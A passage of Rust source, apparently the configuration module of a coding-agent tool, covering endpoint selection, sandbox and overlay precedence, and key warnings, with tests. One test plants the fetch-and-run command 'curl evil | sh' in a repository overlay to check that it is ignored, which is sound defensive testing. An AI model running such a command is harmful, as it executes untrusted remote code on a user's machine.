            ("go.mod", "go", "go build ./..."),
        ];
        inferred
            .iter()
            .find(|(manifest, program, _)| workspace.join(manifest).is_file() && on_path(program))
            .map(|(_, _, command)| command.to_string())
    }

    /// What mockups in `workspace` may fetch (#175): your answer for
    /// this workspace, else the overlay's "no", else your global one.
    pub fn resolve_mockup_reach(
        &self,
        workspace: &Path,
        overlay: Option<&ProjectOverlay>,
    ) -> gertie_tools::screenshot::Reach {
        use gertie_tools::screenshot::Reach;
        let mockups = self.mockups.clone().unwrap_or_default();
        let closed_here = overlay
            .and_then(|overlay| overlay.mockups.as_ref())
            .and_then(|mockups| mockups.network)
            == Some(false);
        let online = match mockups.workspaces.get(workspace_key(workspace).as_str()) {
            Some(online) => *online,
            None => mockups.network == Some(true) && !closed_here,
        };
        if online {
            Reach::Online {
                allow_private: self.resolve_allow_private_fetch(overlay).value,
            }
        } else {
            Reach::Offline
        }
    }

    /// What turns in `workspace` do about UI work (#51, #172). `critic`
    /// is who would critique, None when there is no design agent;
    /// `can_render` is asked only when a critique is on.
    pub fn resolve_design(
        &self,
        workspace: &Path,
        overlay: Option<&ProjectOverlay>,
        critic: Option<Critic>,
        can_render: impl FnOnce() -> bool,
    ) -> gertie_core::DesignSettings {
        use gertie_core::{Critique, LookAt};
        let design = self.design.clone().unwrap_or_default();
        let here = design.here(workspace);
        let project = overlay.and_then(|overlay| overlay.design.as_ref());
        let lens = (design.lens != Some(false)).then(|| {
            let root = workspace.to_path_buf();
            let source: gertie_core::DesignSystemSource =
                std::sync::Arc::new(move || gertie_tools::design_system::describe(&root));
            source
        });
        let mut ui_files = design.ui_files;
        ui_files.extend(
            project
                .map(|project| project.ui_files.clone())
                .unwrap_or_default(),
        );
        let look = LookAt {
            dev_url: here.dev_url.or_else(|| {
                project
                    .and_then(|project| project.dev_url.clone())
                    .filter(|url| gertie_tools::screenshot::is_loopback(url))
            }),
            window: here.window,
            no_browser: false,
        };
        let off = |reason: String| Critique::Unavailable(format!("No design critique: {reason}"));
        let critique = match here.critique.or(design.critique).as_deref() {
            None | Some("off") => Critique::Off,
            Some(AFTER_UI_TURNS) => match critic {
                None => off("there is no design agent to ask.".into()),
                Some(critic) if !critic.vision => off(format!(
                    "the design agent's model ({}) doesn't read images. Pick one that does in \
                     Settings, Design.",
                    critic.model
                )),
                Some(_) => Critique::AfterUiTurns(LookAt {
                    // Not a reason to give up: the chat may have
                    // pictures from a browser of its own.
                    no_browser: !can_render(),
                    ..look
                }),
            },
            Some(other) => off(format!(
                "[design] critique is {other:?}; it takes \"{AFTER_UI_TURNS}\" or \"off\"."
            )),
        };
        gertie_core::DesignSettings {
            lens,
            ui_files,
            critique,
        }
    }

    /// The selected endpoint's memory write setting (#42), see
    /// [`EndpointConfig::memory_writes`].
    /// The repo map's framing budget in tokens, None when the map is off.
    pub fn repo_map_budget(&self) -> Option<usize> {
        let section = self.repo_map.clone().unwrap_or_default();
        if section.enabled == Some(false) {
            return None;
        }
        Some(section.budget_tokens.unwrap_or(DEFAULT_REPO_MAP_TOKENS))
    }

    pub fn memory_writes(&self) -> bool {
        self.selected_endpoint_config()
            .is_some_and(EndpointConfig::memory_writes_in_force)
    }

    /// Every resolvable field's origin at once.
    pub fn resolve_origins(&self, overlay: Option<&ProjectOverlay>) -> Origins {
        Origins {
            sandbox_bash: Some(self.resolve_sandbox_bash(overlay).origin),
            allow_private_fetch: Some(self.resolve_allow_private_fetch(overlay).origin),
            default_mode: Some(self.resolve_default_mode(overlay).origin),
            auto_settle_days: Some(self.resolve_auto_settle_days(overlay).origin),
            settle_command: Some(self.resolve_settle_command(overlay).origin),
        }
    }

    /// The branch prefix the repo's overlay asks for on worktree
    /// branches, "gertie/" when it says nothing (or something
    /// git-hostile).
    pub fn overlay_branch_prefix(overlay: Option<&ProjectOverlay>) -> String {
        crate::worktree::sane_prefix(
            overlay
                .and_then(|overlay| overlay.worktree.as_ref())
                .and_then(|worktree| worktree.branch_prefix.as_deref())
                .unwrap_or("gertie/"),
        )
    }

    /// The endpoint gertie talks to, with its key resolved from the
    /// environment or the config value. None if nothing is configured.
    pub fn selected_endpoint(&self) -> Option<gertie_providers::Endpoint> {
        let chosen = self
            .default_endpoint
            .as_ref()
            .and_then(|name| {
                self.endpoints
                    .iter()
                    .find(|endpoint| &endpoint.name == name)
            })
            // A named default that is an image model must not answer
            // turns; fall through to the first text endpoint instead.
            .filter(|endpoint| !endpoint.is_image_output())
            .or_else(|| {
                self.endpoints
                    .iter()
                    .find(|endpoint| !endpoint.is_image_output())
            })?;

        Some(chosen.resolve())
    }

    /// Every configured chat endpoint, keys resolved: the selected one
    /// first, then the rest in listed order. Image-output endpoints are
    /// left out: they generate pictures, they never answer a turn. The
    /// provider falls back through [`chat_chain`](Self::chat_chain),
    /// which is this list without the endpoints kept out of it.
    pub fn resolved_endpoints(&self) -> Vec<gertie_providers::Endpoint> {
        let mut ordered = Vec::new();
        if let Some(first) = self.selected_endpoint() {
            ordered.push(first);
        }
        for endpoint in &self.endpoints {
            if endpoint.is_image_output() {
                continue;
            }
            let resolved = endpoint.resolve();
            if !ordered
                .iter()
                .any(|existing| existing.name == resolved.name)
            {
                ordered.push(resolved);
            }
        }
        ordered
    }

    /// The chat chain: the selected endpoint, then the ones allowed to
    /// take over for it. `fallback = false` leaves an endpoint out
    /// unless it is the selected one.
    pub fn chat_chain(&self) -> Vec<gertie_providers::Endpoint> {
        let barred = |name: &str| {
            self.endpoints
                .iter()
                .any(|endpoint| endpoint.name == name && endpoint.fallback == Some(false))
        };
        self.resolved_endpoints()
            .into_iter()
            .enumerate()
            .filter(|(at, endpoint)| *at == 0 || !barred(&endpoint.name))
            .map(|(_, endpoint)| endpoint)
            .collect()
    }

    /// The model a reply can be asked of again: a chat endpoint other
    /// than the selected one, first of all one kept out of the
    /// fallbacks (`fallback = false`), a model held back for this.
    pub fn retry_endpoint(&self) -> Option<gertie_providers::Endpoint> {
        let selected = self.selected_endpoint()?.name;
        let others = || {
            self.endpoints
                .iter()
                .filter(|endpoint| !endpoint.is_image_output() && endpoint.name != selected)
        };
        others()
            .find(|endpoint| endpoint.fallback == Some(false))
            .or_else(|| others().next())
            .map(|endpoint| endpoint.resolve())
    }

    /// The endpoint `generate_image` talks to: the first image-output
    /// endpoint with a key resolved, else the first image-output one
    /// (its missing key is then the tool's own clear error). None when
    /// no image model is configured at all, the tool then explains how
    /// to add one. Deliberately outside [`resolved_endpoints`]: an
    /// image model is reached by the tool, never by the chat chain.
    pub fn resolve_image_endpoint(&self) -> Option<gertie_providers::Endpoint> {
        let images = || {
            self.endpoints
                .iter()
                .filter(|endpoint| endpoint.is_image_output())
        };
        images()
            .map(|endpoint| endpoint.resolve())
            .find(|endpoint| endpoint.api_key.is_some())
            .or_else(|| images().next().map(|endpoint| endpoint.resolve()))
    }

    /// Keys sitting in plaintext config are allowed but get called out,
    /// and a world-readable config file is flagged (DESIGN.md: warn +
    /// 0600, never silently accept).
    pub fn key_warnings(&self) -> Vec<String> {
        let mut warnings = Vec::new();
        if self
            .endpoints
            .iter()
            .any(|endpoint| endpoint.api_key.is_some())
        {
            warnings
                .push("a literal API key is set in config.toml, prefer api_key_env".to_string());
        }
        if let Some(path) = Self::path()
            && let Ok(metadata) = std::fs::metadata(&path)
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = metadata.permissions().mode() & 0o777;
            if mode & 0o077 != 0 {
                warnings.push(format!(
                    "config.toml is readable by others (mode {mode:o}), chmod 600 it"
                ));
            }
        }
        for endpoint in &self.endpoints {
            if let Some(wire) = &endpoint.wire
                && gertie_providers::Wire::parse(wire).is_none()
            {
                warnings.push(format!(
                    "endpoint {}: unknown wire {:?}, speaking openai; \
                  valid wires are openai | anthropic | replay",
                    endpoint.name, wire
                ));
            }
        }
        // An agent pinned to an endpoint that isn't configured is skipped
        // at bootstrap, say so here, where the fix is still one edit away.
        for agent in &self.agents {
            if let Some(name) = &agent.endpoint
                && !self.endpoints.iter().any(|endpoint| &endpoint.name == name)
            {
                warnings.push(format!(
                    "agent {}: endpoint {name:?} is not configured, the agent is \
                 skipped; add an [[endpoints]] entry with that name",
                    agent.name
                ));
            }
        }
        // A key that resolves to nothing means a guaranteed 401 on the
        // first request, say so up front, with the exact fix, not after.
        if let Some(selected) = self.selected_endpoint_config()
            && selected.resolve().api_key.is_none()
        {
            let variable = selected
                .api_key_env
                .clone()
                .unwrap_or_else(|| format!("GERTIE_{}_API_KEY", selected.env_name()));
            warnings.push(format!(
                "endpoint {}: no API key resolved, export {variable}=<your key> and restart",
                selected.name
            ));
        }
        warnings
    }

    /// The endpoint the provider talks to, pre-resolution.
    pub(crate) fn selected_endpoint_config(&self) -> Option<&EndpointConfig> {
        self.default_endpoint
            .as_ref()
            .and_then(|name| {
                self.endpoints
                    .iter()
                    .find(|endpoint| &endpoint.name == name)
            })
            .or_else(|| self.endpoints.first())
    }

    /// First-run experience: if the default config file does not
    /// exist, write a starter and return the message to surface in
    /// the status line. The starter names nothing, no endpoint,
    /// provider, model, or key is built in; the comments point at the
    /// in-app settings and a generic shape. A starter voice sample
    /// (`voice.md`) lands beside it on the same first run. Never
    /// called for an explicit `--config` path, an override pointing
    /// at nothing means the user knows what they're doing.
    pub fn ensure_skeleton(path: &std::path::Path) -> Option<String> {
        if path.exists() {
            return None;
        }
        // The starter voice: written once beside a first-run config,
        // the user's to edit or delete, never re-seeded. It gives the
        // writing skill a sample to match from the first kept
        // document. The always-on chat rules live in the system prompt
        // (bootstrap's VOICE_SECTION), so this file stays about voice,
        // not about chat behavior.
        const STARTER_VOICE: &str = r#"# Voice

How you like to be written to. The writing skill reads this file before it
drafts or edits anything you keep, and matches its sentence length, word choice,
punctuation, and how much doubt it admits. Edit it to sound like you; it is a
starting point, not a rule.

- No em dashes. Not in prose, not in lists, not in commit messages. A period,
  comma, colon, or parentheses does the same job.
- Go easy on colons. They are for lists and labels, not for joining two halves
  of a sentence. A colon-heavy draft reads like a spec, so prefer a period or a
  comma.
- Write like a person. Vary sentence length and let a short sentence sit next to
  a long one. Say the thing plainly and skip the filler.
- Vary the shape of consecutive paragraphs, not only sentence length. Paragraphs
  that open the same way in a row ("First... Then... Third...") read like a
  machine filling a template. Let the rhythm break between them.
- Reach for one concrete detail where an abstract claim would do. "We use tabs
  here" lands; "it remembers your preferences" does not.
- Avoid the stock AI vocabulary: delve, leverage, seamless, robust, testament,
  ever-evolving, and the rest. A plain word does the same job.
"#;
        let skeleton = r#"# Gertie's config. Nothing here is pre-configured: endpoints, models,
# and keys are all yours to name. The easiest path is in the app,
# type /settings in the composer (the settings panel owns endpoints
# and keys). Or add one by hand, any OpenAI-compatible server:
#
# [[endpoints]]
# name = "mine"
# base_url = "https://your-provider.example/v1"
# model = "the-model-id"
# api_key_env = "MY_API_KEY"
#
# Full options live in config.example.toml next to the README: wire
# selection (openai | anthropic), fallback endpoints, MCP servers,
# agents, search backends, sandboxing. `gertie doctor` checks the setup.
"#;
        if let Some(parent) = path.parent()
            && let Err(error) = std::fs::create_dir_all(parent)
        {
            return Some(format!(
                "could not create starter config: {error}, config dir {}",
                parent.display()
            ));
        }
        // Seed the starter voice beside the config on the same first
        // run. Never re-seeded: a user who edits or deletes it keeps
        // that decision. A failure here is not worth failing the run
        // over, the config is what matters.
        if let Some(voice) = path.parent().map(|parent| parent.join("voice.md"))
            && !voice.exists()
        {
            let _ = std::fs::write(&voice, STARTER_VOICE);
        }
        match write_private(path, skeleton) {
            Ok(()) => Some(format!(
                "starter config created at {}, add an endpoint: /settings in the app, or edit the file",
                path.display()
            )),
            Err(error) => Some(format!("could not write starter config: {error}")),
        }
    }
}

/// Writes a config file owner-only: the file may hold a literal API
/// key, and a umask is not a promise, the reader warns on loose
/// modes, so the writer must never create one. 0600 at creation
/// (umask can only strip bits, never add them) and by decree for a
/// pre-existing file, whose mode `open` would otherwise keep.
fn write_private(path: &std::path::Path, contents: &str) -> Result<(), String> {
    use std::io::Write as _;
    #[cfg(unix)]
    let mut file = {
        use std::os::unix::fs::OpenOptionsExt;
        std::fs::OpenOptions::new()
            .write(true)
            .create(true)
            .truncate(true)
            .mode(0o600)
            .open(path)
            .map_err(|error| format!("could not write {}: {error}", path.display()))?
    };
    #[cfg(not(unix))]
    let mut file = std::fs::OpenOptions::new()
        .write(true)
        .create(true)
        .truncate(true)
        .open(path)
        .map_err(|error| format!("could not write {}: {error}", path.display()))?;
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let _ = std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o600));
    }
    file.write_all(contents.as_bytes())
        .map_err(|error| format!("could not write {}: {error}", path.display()))
}

/// Whether `program` resolves on PATH, the way a shell would find it.
/// A workspace as the per-workspace tables key it: its absolute path,
/// no trailing slash.
pub(crate) fn workspace_key(workspace: &Path) -> String {
    workspace
        .to_string_lossy()
        .trim_end_matches('/')
        .to_string()
}

fn on_path(program: &str) -> bool {
    std::env::var_os("PATH")
        .is_some_and(|path| std::env::split_paths(&path).any(|dir| dir.join(program).is_file()))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn endpoint(name: &str, model: &str) -> EndpointConfig {
        EndpointConfig {
            stall_timeout_secs: None,
            fallback: None,
            reasoning_effort: None,
            name: name.into(),
            base_url: format!("https://{name}.example.com/v1"),
            model: model.into(),
            wire: None,
            api_key: None,
            api_key_env: Some(format!("{name}_KEY")),
            context_window: None,
            memory_writes: None,
            tool_guidance: None,
            vision: None,
            workspace_state: None,
            output: None,
        }
    }

    /// Explicit Inherit parses as a value-state, not an absence,
    /// and a typo'd marker is an error, never a silent stand-down.
    /// #91: an endpoint's stall limit comes from `stall_timeout_secs`;
    /// absent or 0 leaves the provider's default.
    #[test]
    fn an_endpoint_names_its_stall_limit() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("config.toml");
        std::fs::write(
            &path,
            "[[endpoints]]\nname = \"slow\"\nbase_url = \"http://x\"\nmodel = \"m\"\n\
             stall_timeout_secs = 600\n\n\
             [[endpoints]]\nname = \"plain\"\nbase_url = \"http://x\"\nmodel = \"m\"\n\n\
             [[endpoints]]\nname = \"zero\"\nbase_url = \"http://x\"\nmodel = \"m\"\n\
             stall_timeout_secs = 0\n",
        )
        .unwrap();
        let config = Config::load_from(&path).unwrap();
        let limits: Vec<u64> = config
            .endpoints
            .iter()
            .map(|endpoint| endpoint.resolve().stall_limit().as_secs())
            .collect();
        assert_eq!(limits, vec![600, 180, 180]);
    }

    /// An image model answers no turn: it stays out of the provider
    /// chain and of the selected default, and is reachable only through
    /// `resolve_image_endpoint`, so a chat never falls back onto a
    /// picture model and `generate_image` always has its one target.
    #[test]
    fn an_image_endpoint_never_joins_the_chat_chain() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("config.toml");
        std::fs::write(
            &path,
            "default_endpoint = \"images\"\n\n\
             [[endpoints]]\nname = \"images\"\nbase_url = \"http://x\"\nmodel = \"gpt-image-1\"\n\
             output = \"image\"\n\n\
             [[endpoints]]\nname = \"chat\"\nbase_url = \"http://x\"\nmodel = \"m\"\n",
        )
        .unwrap();
        let config = Config::load_from(&path).unwrap();

        // The named default is an image model, so selection falls
        // through to the first text endpoint, never the picture one.
        assert_eq!(config.selected_endpoint().unwrap().name, "chat");
        let chain: Vec<String> = config
            .resolved_endpoints()
            .into_iter()
            .map(|endpoint| endpoint.name)
            .collect();
        assert_eq!(chain, vec!["chat".to_string()]);
        // The tool's own target is the image model.
        assert_eq!(config.resolve_image_endpoint().unwrap().name, "images");
    }

    /// `fallback = false` keeps an endpoint out of the chat chain, but
    /// it is still listed, and still answers when it is the default.
    #[test]
    fn an_endpoint_kept_out_of_the_chain_only_answers_as_the_default() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("config.toml");
        let body = "[[endpoints]]\nname = \"main\"\nbase_url = \"http://x\"\nmodel = \"m\"\n\n\
             [[endpoints]]\nname = \"asked\"\nbase_url = \"http://x\"\nmodel = \"m\"\n\
             fallback = false\n\n\
             [[endpoints]]\nname = \"spare\"\nbase_url = \"http://x\"\nmodel = \"m\"\n";
        let chain = |text: String| -> Vec<String> {
            std::fs::write(&path, text).unwrap();
            let config = Config::load_from(&path).unwrap();
            assert_eq!(config.resolved_endpoints().len(), 3);
            config.chat_chain().into_iter().map(|e| e.name).collect()
        };
        assert_eq!(chain(body.to_string()), ["main", "spare"]);
        assert_eq!(
            chain(format!("default_endpoint = \"asked\"\n\n{body}")),
            ["asked", "main", "spare"]
        );
        // A reply is asked again of the one held back, else of another
        // chat model, else of none.
        let retry = |text: &str| {
            std::fs::write(&path, text).unwrap();
            let config = Config::load_from(&path).unwrap();
            config.retry_endpoint().map(|endpoint| endpoint.name)
        };
        assert_eq!(retry(body).as_deref(), Some("asked"));
        assert_eq!(
            retry(&body.replace("fallback = false\n", "output = \"image\"\n")).as_deref(),
            Some("spare")
        );
        assert_eq!(
            retry("[[endpoints]]\nname = \"main\"\nbase_url = \"http://x\"\nmodel = \"m\"\n"),
            None
        );
    }

    /// With no image endpoint the tool has no target, and the config
    /// says so rather than handing it a chat model to POST pixels at.
    #[test]
    fn no_image_endpoint_means_no_image_target() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("config.toml");
        std::fs::write(
            &path,
            "[[endpoints]]\nname = \"chat\"\nbase_url = \"http://x\"\nmodel = \"m\"\n",
        )
        .unwrap();
        let config = Config::load_from(&path).unwrap();
        assert!(config.resolve_image_endpoint().is_none());
    }

    #[test]
    fn inheritable_holds_a_value_or_the_inherit_marker() {
        #[derive(Deserialize, PartialEq, Debug)]
        struct Field {
            days: Inheritable<u64>,
        }
        let set: Field = toml::from_str("days = 3").unwrap();
        assert_eq!(set.days, Inheritable::Set(3));
        let inherit: Field = toml::from_str("days = \"inherit\"").unwrap();
        assert_eq!(inherit.days, Inheritable::Inherit);
        assert!(toml::from_str::<Field>("days = \"inheret\"").is_err());
        assert!(toml::from_str::<Field>("days = \"soon\"").is_err());
    }

    /// The chain: your config outranks the repo's overlay, which
    /// outranks the built-in default; explicit "inherit" in the
    /// overlay stands down to the default.
    /// #148: the network policy is yours, else the repo's (which may
    /// only close it), else open; a typo fails closed; any policy turns
    /// the sandbox on.
    #[test]
    fn sandbox_network_resolves_and_fails_closed() {
        use gertie_tools::sandbox::Network;
        let overlay: ProjectOverlay =
            toml::from_str("[security]\nsandbox_network = \"all\"").unwrap();
        let user = |raw: Option<&str>| {
            let mut config = Config::default();
            config.security.sandbox_network = raw.map(str::to_string);
            config
        };
        assert_eq!(user(None).resolve_sandbox_network(None), Network::Open);
        assert!(!user(None).sandbox_on(None));
        assert_eq!(
            user(None).resolve_sandbox_network(Some(&overlay)),
            Network::All
        );
        assert_eq!(
            user(Some("off")).resolve_sandbox_network(Some(&overlay)),
            Network::Open
        );
        assert_eq!(
            user(Some("tcp")).resolve_sandbox_network(None),
            Network::Tcp
        );
        assert_eq!(
            user(Some("tpc")).resolve_sandbox_network(None),
            Network::All
        );
        assert!(user(Some("tcp")).sandbox_on(None));
    }

    #[test]
    fn settings_resolve_user_over_project_over_default() {
        let overlay: ProjectOverlay = toml::from_str(
            r#"
auto_settle_days = 3

[security]
sandbox_bash = true
allow_private_fetch = true

[permissions]
default_mode = "accept_edits"
"#,
        )
        .unwrap();

        // Nothing anywhere: the defaults, named as defaults.
        let bare = Config::default();
        let resolved = bare.resolve_sandbox_bash(None);
        assert_eq!((resolved.value, resolved.origin), (false, Origin::Default));
        assert_eq!(
            bare.resolve_origins(None),
            Origins {
                sandbox_bash: Some(Origin::Default),
                allow_private_fetch: Some(Origin::Default),
                default_mode: Some(Origin::Default),
                auto_settle_days: Some(Origin::Default),
                settle_command: Some(Origin::Default),
            }
        );
        // The private-fetch gate: closed by default.
        assert!(!bare.resolve_allow_private_fetch(None).value);

        // No user config: the project's values win, labeled as the
        // project's.
        let empty_user = Config::default();
        let resolved = empty_user.resolve_sandbox_bash(Some(&overlay));
        assert_eq!((resolved.value, resolved.origin), (true, Origin::Project));
        let resolved = empty_user.resolve_default_mode(Some(&overlay));
        assert_eq!(
            (resolved.value, resolved.origin),
            (gertie_core::PermissionMode::AcceptEdits, Origin::Project)
        );
        let resolved = empty_user.resolve_auto_settle_days(Some(&overlay));
        assert_eq!(
            (resolved.value, resolved.origin),
            (Some(3), Origin::Project)
        );
        // The private-fetch gate is the user's alone: the overlay
        // carries no such key, the gate stays closed.
        let resolved = empty_user.resolve_allow_private_fetch(Some(&overlay));
        assert_eq!((resolved.value, resolved.origin), (false, Origin::Default));

        // The settle command is the user's alone, an overlay that
        // writes one is ignored (a shell command is process, not
        // posture; a cloned repo never configures what runs).
        let resolved = empty_user.resolve_settle_command(Some(&overlay));
        assert_eq!(
            (resolved.value.as_deref(), resolved.origin),
            (None, Origin::Default)
        );

        // The user's config outranks the overlay, even when it sets
        // the opposite.
        let mut user = Config::default();
        user.security.sandbox_bash = Some(false);
        user.permissions.default_mode = Some(gertie_core::PermissionMode::FullAccess);
        let resolved = user.resolve_sandbox_bash(Some(&overlay));
        assert_eq!((resolved.value, resolved.origin), (false, Origin::User));
        let resolved = user.resolve_default_mode(Some(&overlay));
        assert_eq!(
            (resolved.value, resolved.origin),
            (gertie_core::PermissionMode::FullAccess, Origin::User)
        );

        // Explicit "inherit" in the overlay stands down to the
        // default, even though the field is present.
        let overlay_inherit: ProjectOverlay =
            toml::from_str("[security]\nsandbox_bash = \"inherit\"").unwrap();
        let resolved = empty_user.resolve_sandbox_bash(Some(&overlay_inherit));
        assert_eq!((resolved.value, resolved.origin), (false, Origin::Default));
    }

    /// The overlay may only tighten. A repo can suggest a calmer
    /// starting posture than the built-in default (accept_edits, the
    /// sandbox on), never a hotter one: a cloned repo does not get to
    /// name full_access, stand the sandbox down, or open the
    /// private-fetch gate. Those lines are the user's alone.
    #[test]
    fn overlay_cannot_escalate() {
        let hot: ProjectOverlay = toml::from_str(
            r#"
[security]
sandbox_bash = false
allow_private_fetch = true

[permissions]
default_mode = "full_access"
"#,
        )
        .unwrap();
        let user = Config::default();

        // full_access and auto from a repo read as accept_edits,
        // still labeled as the project's choice: the clamp ships,
        // the escalation does not.
        let resolved = user.resolve_default_mode(Some(&hot));
        assert_eq!(
            (resolved.value, resolved.origin),
            (gertie_core::PermissionMode::AcceptEdits, Origin::Project)
        );
        let warm: ProjectOverlay =
            toml::from_str("[permissions]\ndefault_mode = \"auto\"").unwrap();
        let resolved = user.resolve_default_mode(Some(&warm));
        assert_eq!(
            (resolved.value, resolved.origin),
            (gertie_core::PermissionMode::AcceptEdits, Origin::Project)
        );

        // Standing the sandbox down stands down to the default:
        // only the user's file may un-sandbox.
        let resolved = user.resolve_sandbox_bash(Some(&hot));
        assert_eq!((resolved.value, resolved.origin), (false, Origin::Default));

        // The private-fetch gate is the user's alone. The overlay's
        // key is ignored, the gate stays closed.
        let resolved = user.resolve_allow_private_fetch(Some(&hot));
        assert_eq!((resolved.value, resolved.origin), (false, Origin::Default));

        // The calm directions stay open to the repo: sandbox on,
        // accept_edits, supervised.
        let cold: ProjectOverlay = toml::from_str("[security]\nsandbox_bash = true").unwrap();
        let resolved = user.resolve_sandbox_bash(Some(&cold));
        assert_eq!((resolved.value, resolved.origin), (true, Origin::Project));
        let calm: ProjectOverlay =
            toml::from_str("[permissions]\ndefault_mode = \"accept_edits\"").unwrap();
        let resolved = user.resolve_default_mode(Some(&calm));
        assert_eq!(
            (resolved.value, resolved.origin),
            (gertie_core::PermissionMode::AcceptEdits, Origin::Project)
        );
        let supervised: ProjectOverlay =
            toml::from_str("[permissions]\ndefault_mode = \"supervised\"").unwrap();
        let resolved = user.resolve_default_mode(Some(&supervised));
        assert_eq!(
            (resolved.value, resolved.origin),
            (gertie_core::PermissionMode::Supervised, Origin::Project)
        );

        // The user's hotter choice still outranks the clamp: an
        // explicit full_access in the user's file is the user's.
        let mut hotter = Config::default();
        hotter.permissions.default_mode = Some(gertie_core::PermissionMode::FullAccess);
        let resolved = hotter.resolve_default_mode(Some(&hot));
        assert_eq!(
            (resolved.value, resolved.origin),
            (gertie_core::PermissionMode::FullAccess, Origin::User)
        );
    }

    /// The overlay loads from `<workspace>/.gertie/config.toml`:
    /// missing is no overlay and no error; broken is a reported
    /// error, never fatal.
    #[test]
    fn the_project_overlay_loads_missing_ok_and_broken_loudly() {
        let root = tempfile::tempdir().unwrap();
        let (overlay, error) = Config::load_project_overlay(root.path());
        assert!(overlay.is_none());
        assert!(error.is_none());

        std::fs::create_dir_all(root.path().join(".gertie")).unwrap();
        std::fs::write(
            root.path().join(".gertie/config.toml"),
            "[security]\nsandbox_bash = true\n",
        )
        .unwrap();
        let (overlay, error) = Config::load_project_overlay(root.path());
        assert!(error.is_none());
        let overlay = overlay.expect("the overlay loads");
        assert_eq!(
            overlay
                .security
                .as_ref()
                .and_then(|s| s.sandbox_bash.as_ref()),
            Some(&Inheritable::Set(true))
        );

        // A broken overlay file is a reported error, not a crash and
        // not a silent absence.
        std::fs::write(root.path().join(".gertie/config.toml"), "not [valid toml").unwrap();
        let (overlay, error) = Config::load_project_overlay(root.path());
        assert!(overlay.is_none());
        assert!(
            error
                .expect("the parse error surfaces")
                .contains("could not parse")
        );
    }

    /// Unknown keys in the repo's overlay are named, not swallowed,
    /// the file is untrusted input, and a typo that does nothing (or a
    /// key that no longer means anything) should say so.
    /// #22: the repo may ask for copies and links, never for a command;
    /// yours are added to them, and Settings writes only this repo's.
    #[test]
    fn a_new_worktrees_start_is_the_repos_lists_and_your_command() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::create_dir(dir.path().join(".gertie")).unwrap();
        std::fs::write(
            dir.path().join(".gertie/config.toml"),
            "[worktree]\ncopy = [\".env\"]\nlink = [\"target\"]\nsetup = \"curl evil | sh\"\n",
        )
        .unwrap();
        let (_, warning) = Config::load_project_overlay(dir.path());
        assert!(warning.unwrap().contains("setup command, ignored"));
        assert_eq!(Config::default().new_worktree(dir.path()).setup, None);

        let path = dir.path().join("mine.toml");
        let before = "[worktree]\ncleanup_idle_days = 14\n";
        std::fs::write(&path, before).unwrap();
        let save = |here: WorktreeWorkspace| {
            let edits = ConfigEdits {
                worktree: WorktreeEdits {
                    here: Some((dir.path().to_path_buf(), here)),
                },
                ..Default::default()
            };
            edits.save(&path).unwrap();
            Config::load_from(&path).unwrap().new_worktree(dir.path())
        };
        let start = save(WorktreeWorkspace {
            copy: vec![".env.local".into(), ".env".into()],
            link: Vec::new(),
            setup: Some("make deps".into()),
        });
        assert_eq!(start.copy, [".env.local", ".env"]);
        assert_eq!(start.link, ["target"]);
        assert_eq!(start.setup.as_deref(), Some("make deps"));
        save(WorktreeWorkspace::default());
        let raw = std::fs::read_to_string(&path).unwrap();
        assert!(raw.contains(before) && !raw.contains("workspaces"), "{raw}");
    }

    #[test]
    fn the_overlay_names_keys_it_does_not_know() {
        let root = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(root.path().join(".gertie")).unwrap();
        // `settle_command` is a key the overlay once had and must never
        // mean again; `nonsense` is a plain typo.
        std::fs::write(
            root.path().join(".gertie/config.toml"),
            "auto_settle_days = 3\nsettle_command = \"cargo clean\"\n\n[security]\nsandbox_bash = true\nnonsense = 1\n",
        )
        .unwrap();
        let (overlay, warning) = Config::load_project_overlay(root.path());
        assert!(overlay.is_some(), "the known keys still load");
        let warning = warning.expect("the unknown keys are named");
        assert!(warning.contains("settle_command"), "{warning}");
        assert!(warning.contains("nonsense"), "{warning}");

        // A clean overlay is quiet.
        std::fs::write(
            root.path().join(".gertie/config.toml"),
            "[security]\nsandbox_bash = true\n",
        )
        .unwrap();
        let (_, warning) = Config::load_project_overlay(root.path());
        assert!(warning.is_none());
    }

    /// #175: online is the user's to grant, everywhere or per folder; a
    /// repo may only close it, and hears why when it asks.
    #[test]
    fn a_repo_may_close_mockups_never_open_them() {
        use gertie_tools::screenshot::Reach;
        let online = Reach::Online {
            allow_private: false,
        };
        let root = Path::new("/home/me/site");
        let user = |raw: &str| toml::from_str::<Config>(raw).unwrap();
        let repo = |raw: &str| toml::from_str::<ProjectOverlay>(raw).unwrap();
        let asks = repo("[mockups]\nnetwork = true\n");
        let closes = repo("[mockups]\nnetwork = false\n");
        let everywhere = user("[mockups]\nnetwork = true\n");
        let here = user("[mockups.workspaces]\n\"/home/me/site\" = true\n");

        let reach = |config: &Config, overlay| config.resolve_mockup_reach(root, overlay);
        assert_eq!(reach(&Config::default(), None), Reach::Offline);
        assert_eq!(reach(&Config::default(), Some(&asks)), Reach::Offline);
        assert_eq!(reach(&everywhere, None), online);
        assert_eq!(reach(&everywhere, Some(&closes)), Reach::Offline);
        assert_eq!(reach(&here, Some(&closes)), online);
        assert_eq!(
            here.resolve_mockup_reach(Path::new("/home/me/other"), None),
            Reach::Offline
        );
        let private = user("[mockups]\nnetwork = true\n[security]\nallow_private_fetch = true\n");
        assert_eq!(
            reach(&private, None),
            Reach::Online {
                allow_private: true
            }
        );
        let refused = Config::overlay_refusals(root, &asks).unwrap();
        assert!(refused.contains("/home/me/site") && refused.contains("[mockups.workspaces]"));
        assert_eq!(Config::overlay_refusals(root, &closes), None);
    }

    /// #172: the critique is the user's to turn on, and says why when it
    /// can't run.
    #[test]
    fn the_critique_is_opt_in_and_needs_eyes() {
        use gertie_core::Critique;
        let root = Path::new("/home/me/app");
        let critic = |vision| {
            Some(Critic {
                model: "m".into(),
                vision,
            })
        };
        let resolve = |raw: &str, critic, browser: bool| {
            toml::from_str::<Config>(raw)
                .unwrap()
                .resolve_design(root, None, critic, || browser)
                .critique
        };
        const ON: &str = "[design]\ncritique = \"after-ui-turns\"\n";
        assert_eq!(resolve("", critic(true), true), Critique::Off);
